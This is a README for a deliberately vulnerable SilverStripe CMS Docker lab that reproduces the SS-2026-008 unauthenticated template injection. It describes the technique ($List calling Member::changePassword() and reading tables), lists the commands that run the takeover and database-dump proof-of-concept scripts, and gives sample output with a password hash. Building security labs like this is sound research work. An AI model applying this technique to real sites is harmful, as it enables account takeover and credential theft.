# Lab A — SS-2026-008 unauthenticated account takeover & DB read

A deliberately vulnerable SilverStripe CMS 6 stack for reproducing the
**SS-2026-008** unauthenticated template injection: resetting an admin's password
(account takeover) and reading arbitrary database tables.

| Component | Version | Why |
|---|---|---|
| `silverstripe/framework` | 6.3.9 | unauth form-method dispatch (no `checkAccessAction`) |
| `silverstripe/template-engine` | 1.0.2 | `ftp://` template load (stream-wrapper); `<%t %>` already patched |
| PHP | 8.3 | — |
| Mode | `live` (production) | proves the flaw is not dev-mode-only |

**Impact:** unauthenticated **account takeover** — a template can call
`Member::changePassword()` via `$List('…').filter(…)`, so an attacker resets the
admin's password and logs in. The same `$List` global also reads any
DataObject-backed table (hashes, tokens, config). No direct RCE on this build
(template-engine 1.0.2 fixed `<%t %>`); see **Lab B** for the RCE chain.

## Run

```bash
docker compose up -d --build
# web: http://127.0.0.1:8091   (entrypoint runs dev/build + seeds a demo Member)
```

Wait for the log line `starting Apache`, then confirm:

```bash
curl -s -o /dev/null -w '%{http_code}\n' http://127.0.0.1:8091/Security/login   # 200
```

## Exploit it

From the repository root (the scripts host their own attacker FTP):

```bash
# account takeover — reset the admin's password and log in
TARGET=http://127.0.0.1:8091 VICTIM=admin@lab.local ./ss2026008_takeover_poc.sh

# database read — dump the Member table
TARGET=http://127.0.0.1:8091 ./ss2026008_poc.sh
# -> ROW|ID=1;Email=admin@lab.local;...;PasswordHash=$2y$10$...
```

`LISTEN_HOST` defaults to `host.docker.internal` (how the container reaches the
attacker FTP on your host); override if needed.

## Tear down

```bash
docker compose down -v
```

## Seeded data

The entrypoint seeds `admin@lab.local` / `adminlab` into the `Member` table so the
DB-read PoC returns a credential hash. The `SS_DEFAULT_ADMIN` (`admin`/`adminlab`)
also exists for `/admin`.

> Vulnerable by design. Run only on an isolated host. Do not expose to a network.
